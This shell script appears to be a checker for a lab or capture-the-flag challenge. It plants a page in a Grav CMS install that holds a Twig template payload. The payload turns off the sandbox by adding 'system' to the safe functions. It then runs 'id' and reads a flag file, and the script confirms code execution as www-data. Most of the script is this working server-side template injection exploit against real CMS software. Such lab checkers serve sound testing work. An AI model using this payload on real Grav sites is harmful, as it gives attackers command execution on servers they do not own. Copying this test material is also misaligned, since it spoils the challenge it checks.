#!/bin/sh
set -eu
: "${EXPECTED_WEB_FLAG:?EXPECTED_WEB_FLAG is required}"
page=/var/www/html/racers/user/pages/99.race-ci-rce
mkdir -p "$page"
cat > "$page/default.md" <<'EOF'
---
title: Race CI RCE Validation
process:
  twig: true
---

{% set arr = {'1':'system', '2':'foo'} %}
{{ var_dump(grav.twig.twig_vars['config'].set('system.twig.safe_functions', arr)) }}
{{ system('id') }}
{{ system('cat /var/lib/race/web.txt') }}
EOF
chown -R www-data:www-data "$page"
trap 'rm -rf "$page"' EXIT
body=$(curl -fsS "http://127.0.0.1/racers/race-ci-rce")
printf '%s' "$body" | grep -q 'uid=33(www-data)'
if ! printf '%s' "$body" | grep -Fq "$EXPECTED_WEB_FLAG"; then
    echo "DEBUG: Twig response did not contain the Web Flag"
    printf '%s\n' "$body" | tail -n 30
    echo "DEBUG: Web Flag file as www-data:"
    /usr/bin/sudo -u www-data /bin/cat /var/lib/race/web.txt || true
    echo "DEBUG: Web Flag file metadata:"
    stat -c '%U:%G:%a %n' /var/lib/race/web.txt || true
    exit 1
fi
echo "PASS: Grav 1.7.43 Twig sandbox bypass executed as www-data and returned the Web Flag"
